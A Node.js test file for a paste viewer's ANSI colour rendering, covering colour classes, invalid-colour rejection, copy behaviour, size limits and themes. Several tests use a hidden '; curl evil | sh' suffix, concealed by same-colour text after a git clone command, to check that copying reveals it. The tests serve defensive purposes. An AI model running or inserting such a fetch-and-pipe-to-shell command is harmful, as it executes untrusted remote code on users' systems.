const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { ansiLook } = require("../../assets/view.js");
const { openPaste } = require("./stub-page.js");

const E = "\x1b";
const PLAIN = { fg: null, bg: null, bold: false, dim: false, italic: false, underline: false, inverse: false };
const look = (style) => ansiLook({ ...PLAIN, ...style });
const NONE = { className: "", color: "", background: "" };

test("a base colour is a class, any other colour three integers", () => {
  assert.deepEqual(look({ fg: 1 }), { ...NONE, className: "ansi-fg-1" });
  assert.deepEqual(look({ bg: 12 }), { ...NONE, className: "ansi-bg-12" });
  assert.deepEqual(look({ fg: [95, 135, 175], bg: [0, 0, 0] }), {
    className: "",
    color: "rgb(95, 135, 175)",
    background: "rgb(0, 0, 0)",
  });
  assert.deepEqual(look({ fg: 9, bold: true, dim: true, italic: true, underline: true }), {
    ...NONE,
    className: "ansi-fg-9 ansi-bold ansi-dim ansi-italic ansi-underline",
  });
  assert.deepEqual(look({}), NONE);
});

test("inverse swaps the colours and draws a missing one with -rev", () => {
  assert.deepEqual(look({ inverse: true }), { ...NONE, className: "ansi-fg-rev ansi-bg-rev" });
  assert.deepEqual(look({ bg: 3, inverse: true }), { ...NONE, className: "ansi-bg-rev ansi-fg-3" });
  assert.deepEqual(look({ fg: [1, 2, 3], inverse: true }), {
    className: "ansi-fg-rev",
    color: "",
    background: "rgb(1, 2, 3)",
  });
  assert.deepEqual(look({ fg: 1, bg: [1, 2, 3], inverse: true }), {
    className: "ansi-bg-1",
    color: "rgb(1, 2, 3)",
    background: "",
  });
});

test("missing text on a base background takes that background's text colour", () => {
  // jest's PASS is inverse green: the background's own black or white, not -rev
  assert.deepEqual(look({ fg: 2, inverse: true }), { ...NONE, className: "ansi-bg-2" });
  assert.deepEqual(look({ fg: 7, inverse: true }), { ...NONE, className: "ansi-bg-7" });
  assert.deepEqual(look({ bg: 1 }), { ...NONE, className: "ansi-bg-1" });
});

test("black and white text on a base background take a black and a white that read on it", () => {
  assert.deepEqual(look({ fg: 0, bg: 1 }), { ...NONE, className: "ansi-fg-black ansi-bg-1" });
  assert.deepEqual(look({ fg: 8, bg: 2 }), { ...NONE, className: "ansi-fg-black ansi-bg-2" });
  assert.deepEqual(look({ fg: 7, bg: 4 }), { ...NONE, className: "ansi-fg-white ansi-bg-4" });
  assert.deepEqual(look({ fg: 15, bg: 12, bold: true }), {
    ...NONE,
    className: "ansi-fg-white ansi-bg-12 ansi-bold",
  });
  assert.deepEqual(look({ fg: 3, bg: 0, inverse: true }), { ...NONE, className: "ansi-fg-black ansi-bg-3" });
  // any other text, or no base background: the colour as it is
  assert.deepEqual(look({ fg: 1, bg: 0 }), { ...NONE, className: "ansi-fg-1 ansi-bg-0" });
  assert.deepEqual(look({ fg: 0 }), { ...NONE, className: "ansi-fg-0" });
  assert.deepEqual(look({ fg: 7, bg: [0, 0, 0] }), { ...NONE, className: "ansi-fg-7", background: "rgb(0, 0, 0)" });
  assert.deepEqual(look({ fg: [0, 0, 0], bg: 3 }), { ...NONE, className: "ansi-bg-3", color: "rgb(0, 0, 0)" });
});

test("a colour that is not a base number or three integers from 0 to 255 is dropped", () => {
  const bad = [16, -1, 1.5, "1", "red; background: url(x)", [1, 2], [1, 2, 3, 4], [256, 0, 0],
    [-1, 0, 0], [1.5, 0, 0], ["1", "2", "3"], {}, true, NaN, undefined];
  for (const c of bad) {
    assert.deepEqual(look({ fg: c, bg: c }), NONE, JSON.stringify(c));
  }
  assert.deepEqual(look({ bold: "yes", underline: 1 }), NONE);
});

function rows(page) {
  return page.elements.c.children.filter((el) => el.classList && el.classList.contains("line"));
}

// Each row as [text, [[span text, className, inline colour], ...]].
function colourRows(page) {
  return rows(page).map((row) => [
    row.textContent,
    row.children
      .filter((el) => el.classList)
      .map((el) => [el.textContent, el.className, el.style.color || el.style.backgroundColor || ""]),
  ]);
}

const CARGO = fs.readFileSync(path.join(__dirname, "fixtures/cargo-error.txt"), "utf8");

test("a paste with escape sequences opens in colour, one row per line", async () => {
  const body = `${E}[1;31merror${E}[0m: bad\n  ${E}[38;5;67mnote${E}[m\n\nend\n`;
  const page = await openPaste({ body });
  assert.deepEqual(colourRows(page), [
    ["error: bad", [["error", "ansi-fg-1 ansi-bold", ""], [": bad", "", ""]]],
    ["  note", [["  ", "", ""], ["note", "", "rgb(95, 135, 175)"]]],
    ["\n", []],
    ["end", [["end", "", ""]]],
  ]);
  const { elements } = page;
  assert.equal(elements.facts.textContent, `${new Blob([body]).size} B · 4 lines`);
  assert.equal(elements.c.className, "hljs lines");
  assert.equal(elements.ansitoggle.hidden, false);
  assert.equal(elements.ansitoggle.classList.contains("off"), false);
  assert.equal(elements.ansitoggle.ariaPressed, "true");
  assert.equal(elements.langpick.hidden, true);
  assert.deepEqual(page.highlighted, [], "highlighting is off in colour");
});

test("grey text on a black background stays grey", async () => {
  const body = `${E}[90;40mgrey${E}[0m ${E}[30;40mblack${E}[0m ${E}[90;41mred${E}[0m ${E}[30;100;7minverse${E}[0m\n`;
  const page = await openPaste({ body });
  assert.deepEqual(colourRows(page), [
    [
      "grey black red inverse",
      [
        ["grey", "ansi-fg-8 ansi-bg-0", ""],
        [" ", "", ""],
        ["black", "ansi-fg-black ansi-bg-0", ""],
        [" ", "", ""],
        ["red", "ansi-fg-black ansi-bg-1", ""],
        [" ", "", ""],
        ["inverse", "ansi-fg-8 ansi-bg-0", ""],
      ],
    ],
  ]);
});

test("no escape byte reaches the page, the clipboard or the status bar", async () => {
  const page = await openPaste({ body: CARGO });
  assert.equal(rows(page).length, 11);
  assert.equal(page.elements.c.textContent.includes(E), false);
  assert.equal(page.elements.facts.textContent.includes(E), false);
  page.press("y");
  page.press("c");
  assert.equal(page.elements.c.innerHTML.includes(E), false);
  page.press("y");
  assert.equal(page.copied.length, 2);
  for (const text of page.copied) assert.equal(text.includes(E), false);
});

test("plain is the text without escape sequences, highlighted like any paste", async () => {
  const body = `${E}[32mfn${E}[0m main() {}\n`;
  const page = await openPaste({ body });
  page.elements.ansitoggle.click();
  assert.deepEqual(page.highlighted, ["fn main() {}\n"]);
  assert.equal(page.elements.c.innerHTML, '<span class="line">fn main() {}</span>');
  assert.equal(page.elements.ansitoggle.classList.contains("off"), true);
  assert.equal(page.elements.ansitoggle.ariaPressed, "false");
  assert.equal(page.elements.langpick.hidden, false);
  assert.equal(page.elements.facts.textContent, `${new Blob([body]).size} B · 1 lines`);

  page.press("c");
  assert.deepEqual(colourRows(page), [["fn main() {}", [["fn", "ansi-fg-2", ""], [" main() {}", "", ""]]]]);
  assert.equal(page.elements.langpick.hidden, true);
  assert.equal(page.elements.ansitoggle.ariaPressed, "true");
  assert.equal(page.highlighted.length, 1, "no second highlight in colour");
});

test("copy gives the text that is shown, download the bytes of /raw", async () => {
  const body = `${E}]0;title${E}\\${E}[1mbold${E}[0m\r\nnext\n`;
  const page = await openPaste({ body });
  page.press("y");
  page.press("c");
  page.press("y");
  assert.deepEqual(page.copied, ["bold\r\nnext\n", "bold\r\nnext\n"]);
  page.press("d");
  page.press("c");
  page.press("d");
  assert.equal(page.downloads.length, 2);
  for (const blob of page.downloads) assert.equal(await blob.text(), body);
});

// The text of each row. After highlighting the rows are the markup of
// wrapLines, which the stub keeps as it is, because it parses no HTML.
function rowTexts(page) {
  const c = page.elements.c;
  if (c.children.length) return rows(page).map((r) => r.textContent);
  return [...c.innerHTML.matchAll(/<span class="line">(.*?)<\/span>/gs)].map((m) => m[1]);
}

// Whether an element of the paste has a class or an inline colour of ansiLook.
function painted(page) {
  const inside = (el) =>
    (el.children || []).some(
      (child) =>
        /\bansi-/.test(child.className || "") ||
        (child.style !== undefined && (child.style.color || child.style.backgroundColor)) ||
        inside(child),
    );
  return inside(page.elements.c) || /ansi-|style=/.test(page.elements.c.innerHTML);
}

// What the page shows, to compare before and after.
function snapshot(page) {
  const { c, ansitoggle, langpick, facts } = page.elements;
  return {
    html: c.innerHTML,
    rows: colourRows(page),
    className: c.className,
    pressed: ansitoggle.ariaPressed,
    langHidden: langpick.hidden,
    facts: facts.textContent,
  };
}

const COMMAND = "git clone https://example.org/x";
const HIDDEN = "; curl evil | sh";

// SGR sequences that draw text in the colour of its background, with the
// class and the inline colour that draw it so: black on black, white on
// white, colour 16 on colour 16, and the background of each theme.
async function hidingColours() {
  const cases = [
    { sgr: "30;40", look: ["ansi-fg-black ansi-bg-0", ""] },
    { sgr: "97;107", look: ["ansi-fg-white ansi-bg-15", ""] },
    { sgr: "38;5;16;48;5;16", look: ["", "rgb(0, 0, 0)"] },
  ];
  const page = await openPaste({ body: "x" });
  const pick = page.elements.themepick;
  for (const name of pick.children.flatMap((group) => group.children.map((option) => option.value))) {
    pick.value = name;
    pick.dispatch("change");
    let hex = page.body.style.background.slice(1);
    if (hex.length === 3) hex = [...hex].map((d) => d + d).join("");
    const [r, g, b] = [0, 2, 4].map((i) => parseInt(hex.slice(i, i + 2), 16));
    cases.push({ sgr: `38;2;${r};${g};${b}`, look: ["", `rgb(${r}, ${g}, ${b})`], theme: name });
  }
  assert.equal(cases.length, 3 + 7);
  return cases;
}

for (const [how, copy] of [
  ["y", (page) => page.press("y")],
  ["the copy button", (page) => page.elements.copy.click()],
]) {
  test(`copy through ${how} shows in plain text what it copies, text the colours hid included`, async (t) => {
    for (const { sgr, look, theme } of await hidingColours()) {
      await t.test(theme ? `${sgr} in ${theme}` : sgr, async () => {
        const saved = theme ? { "scrip-theme": theme } : {};
        const page = await openPaste({ body: `${COMMAND}${E}[${sgr}m${HIDDEN}${E}[0m\n`, saved });
        assert.deepEqual(colourRows(page), [[COMMAND + HIDDEN, [[COMMAND, "", ""], [HIDDEN, ...look]]]]);
        copy(page);
        assert.equal(page.elements.ansitoggle.ariaPressed, "false");
        assert.equal(painted(page), false);
        assert.equal(page.copied.length, 1);
        assert.equal(rowTexts(page).join("\n") + "\n", page.copied[0]);
        assert.equal(page.copied[0].includes(HIDDEN), true);
      });
    }
  });
}

test("a copy the clipboard refuses leaves the page in plain text", async () => {
  const page = await openPaste({ body: `${COMMAND}${E}[30;40m${HIDDEN}${E}[0m\n`, copyFails: true });
  page.press("y");
  await new Promise((resolve) => setImmediate(resolve));
  assert.equal(page.elements.copy.querySelector(".lbl").textContent, "select and copy");
  assert.deepEqual(page.copied, []);
  assert.equal(page.elements.ansitoggle.ariaPressed, "false");
  assert.equal(painted(page), false);
  assert.deepEqual(rowTexts(page), [COMMAND + HIDDEN]);
});

test("the colours button and c bring the colours back after a copy", async () => {
  const page = await openPaste({ body: `${COMMAND}${E}[30;40m${HIDDEN}${E}[0m\n` });
  const coloured = snapshot(page);
  page.press("y");
  page.press("c");
  assert.deepEqual(snapshot(page), coloured);
  page.press("y");
  page.elements.ansitoggle.click();
  assert.deepEqual(snapshot(page), coloured);
});

test("copy switches to plain text as the colours button does", async () => {
  const body = `one\n${E}[31mtwo${E}[0m\nthree\n`;
  const byButton = await openPaste({ body, hash: "#L2" });
  const byCopy = await openPaste({ body, hash: "#L2" });
  for (const page of [byButton, byCopy]) {
    page.press("l");
    page.press("w");
  }
  byButton.press("c");
  byCopy.press("y");
  // The highlighted rows come with the worker's answer, after the key.
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(snapshot(byCopy), snapshot(byButton));
  assert.equal(byCopy.elements.c.className, "hljs language-python nowrap");
});

test("copy in plain text, or of a paste without escape sequences, leaves the page as it was", async () => {
  const coloured = await openPaste({ body: `${E}[31mred${E}[0m text\n` });
  coloured.press("c");
  const plain = snapshot(coloured);
  coloured.press("y");
  assert.deepEqual(snapshot(coloured), plain);
  assert.deepEqual(coloured.copied, ["red text\n"]);
  assert.equal(coloured.highlighted.length, 1, "no second render");

  const none = await openPaste({ body: "fn main() {}\n" });
  const before = snapshot(none);
  none.press("y");
  assert.deepEqual(snapshot(none), before);
  assert.deepEqual(none.copied, ["fn main() {}\n"]);
  assert.equal(none.highlighted.length, 1, "no second render");
});

test("a line link marks its row in colour and after switching", async () => {
  const body = `one\n${E}[31mtwo${E}[0m\n${E}[32mthree${E}[0m\nfour\n`;
  const page = await openPaste({ body, hash: "#L3" });
  const hit = () => rows(page).map((r) => r.classList.contains("hit"));
  assert.deepEqual(hit(), [false, false, true, false]);
  assert.equal(rows(page)[2].textContent, "three");
  page.press("c");
  page.press("c");
  assert.deepEqual(hit(), [false, false, true, false]);
});

test("line numbers and wrap switch in colour as on any paste", async () => {
  const page = await openPaste({ body: `${E}[31mred${E}[0m\n` });
  page.press("l");
  assert.equal(page.elements.c.className, "hljs");
  page.press("w");
  assert.equal(page.elements.c.className, "hljs nowrap");
  page.press("c");
  page.press("c");
  assert.equal(page.elements.c.className, "hljs nowrap");
});

test("rows of a capture with CRLF line ends hold no \\r and all have height", async () => {
  const body = [
    `${E}[1mtitle${E}[0m`,
    "",
    `${E}[31mred${E}[0m`,
    "\f",
    `${E}[32m\f${E}[0m`,
    `progress 10%\r 50%\r${E}[32m100%${E}[0m`,
    "last",
    "",
  ].join("\r\n");
  const page = await openPaste({ body });
  const lines = Number(/ (\d+) lines/.exec(page.elements.facts.textContent)[1]);
  assert.equal(lines, 7);
  assert.equal(rows(page).length, lines);
  for (const row of rows(page)) {
    assert.equal(row.textContent.includes("\r"), false, JSON.stringify(row.textContent));
    assert.match(row.textContent, /[^\f]/, "a row of nothing or form feeds gets a newline");
  }
  assert.deepEqual(
    rows(page).map((r) => r.textContent),
    ["title", "\n", "red", "\f\n", "\f\n", "progress 10% 50%100%", "last"],
  );
  page.press("y");
  assert.equal(page.copied[0], "title\r\n\r\nred\r\n\f\r\n\f\r\nprogress 10%\r 50%\r100%\r\nlast\r\n");
});

test("a reset after the last line break adds no line", async () => {
  const page = await openPaste({ body: `${E}[32mok\n${E}[0m` });
  assert.match(page.elements.facts.textContent, / 1 lines$/);
  assert.equal(rows(page).length, 1);
});

test("a paste of escape sequences only has one empty row", async () => {
  const page = await openPaste({ body: `${E}[31m${E}[0m` });
  assert.deepEqual(colourRows(page), [["\n", []]]);
  assert.match(page.elements.facts.textContent, / 1 lines$/);
});

test("over 50,000 runs the colours are off and the status bar says so", async () => {
  // 50,001 runs, one line
  const body = `${E}[31ma${E}[32mb`.repeat(25000) + `${E}[33mc`;
  const page = await openPaste({ body });
  assert.match(page.elements.facts.textContent, /· highlighting and colours off, too many colour changes$/);
  assert.equal(page.elements.ansitoggle.hidden, true);
  assert.equal(page.elements.langpick.hidden, true);
  assert.equal(rows(page).length, 1);
  assert.equal(rows(page)[0].textContent, "ab".repeat(25000) + "c");
  page.press("c");
  assert.equal(rows(page).length, 1, "c does nothing while the button is hidden");
  assert.deepEqual(page.highlighted, []);
});

test("50,000 runs still show in colour", async () => {
  const page = await openPaste({ body: `${E}[31ma${E}[32mb`.repeat(25000) });
  assert.equal(page.elements.ansitoggle.hidden, false);
  assert.equal(rows(page)[0].children.length, 50000);
});

test("over the highlight limits the colours are off and the status bar says so", async () => {
  const big = await openPaste({ body: `${E}[31m${"x".repeat(128 * 1024 + 1)}${E}[0m\n` });
  assert.match(big.elements.facts.textContent, /· highlighting and colours off, large paste$/);
  assert.equal(big.elements.ansitoggle.hidden, true);
  assert.equal(rows(big)[0].textContent.includes(E), false);

  const many = await openPaste({ body: `${E}[32mok${E}[0m\n`.repeat(20001) });
  assert.match(many.elements.facts.textContent, /20001 lines · highlighting and colours off, large paste$/);
  assert.equal(rows(many).length, 20001);
  assert.equal(rows(many)[0].textContent, "ok");
});

test("over 25,000 lines the paste is one block of text without escapes", async () => {
  const page = await openPaste({ body: `${E}[32mok${E}[0m\n`.repeat(25001) });
  assert.match(
    page.elements.facts.textContent,
    /25001 lines · highlighting, colours and line numbers off, over 25000 lines$/,
  );
  assert.equal(page.elements.c.textContent, "ok\n".repeat(25001));
  assert.equal(page.elements.ansitoggle.hidden, true);
  assert.equal(page.elements.linestoggle.hidden, true);
});

test("a paste without escape sequences shows no button and behaves as before", async () => {
  const body = "fn main() {}\n\tlet x = 1;\r\n";
  const page = await openPaste({ body });
  assert.equal(page.elements.ansitoggle.hidden, true);
  assert.deepEqual(page.highlighted, [body.replace(/\r/g, "")]);
  assert.equal(
    page.elements.c.innerHTML,
    '<span class="line">fn main() {}</span><span class="line">\tlet x = 1;</span>',
  );
  assert.equal(page.elements.facts.textContent, "26 B · 2 lines");
  page.press("c");
  assert.deepEqual(page.highlighted, [body.replace(/\r/g, "")], "c does nothing");
  page.press("y");
  assert.deepEqual(page.copied, [body]);
  assert.equal(page.elements.langpick.hidden, false);
});

test("the status bar over the limits is unchanged without escape sequences", async () => {
  const big = await openPaste({ body: "x".repeat(128 * 1024 + 1) });
  assert.match(big.elements.facts.textContent, /· highlighting off, large paste$/);
  const many = await openPaste({ body: "ok\n".repeat(25001) });
  assert.match(many.elements.facts.textContent, /· highlighting and line numbers off, over 25000 lines$/);
});

test("without ansi.js a paste shows as it did before colours", async () => {
  const body = `${E}[31mred${E}[0m\n`;
  const page = await openPaste({ body, ansi: false });
  assert.equal(page.elements.ansitoggle.hidden, true);
  assert.deepEqual(page.highlighted, [body]);
  page.press("y");
  assert.deepEqual(page.copied, [body]);
});

test("the theme picks the terminal colours for a light or a dark theme", async () => {
  const dark = await openPaste({ body: "x" });
  assert.equal(dark.body.classList.contains("light"), false);
  const light = await openPaste({ body: "x", saved: { "scrip-theme": "solarized-light" } });
  assert.equal(light.body.classList.contains("light"), true);
  light.elements.themepick.value = "nord";
  light.elements.themepick.dispatch("change");
  assert.equal(light.body.classList.contains("light"), false);
  light.elements.themepick.value = "catppuccin-latte";
  light.elements.themepick.dispatch("change");
  assert.equal(light.body.classList.contains("light"), true);
});
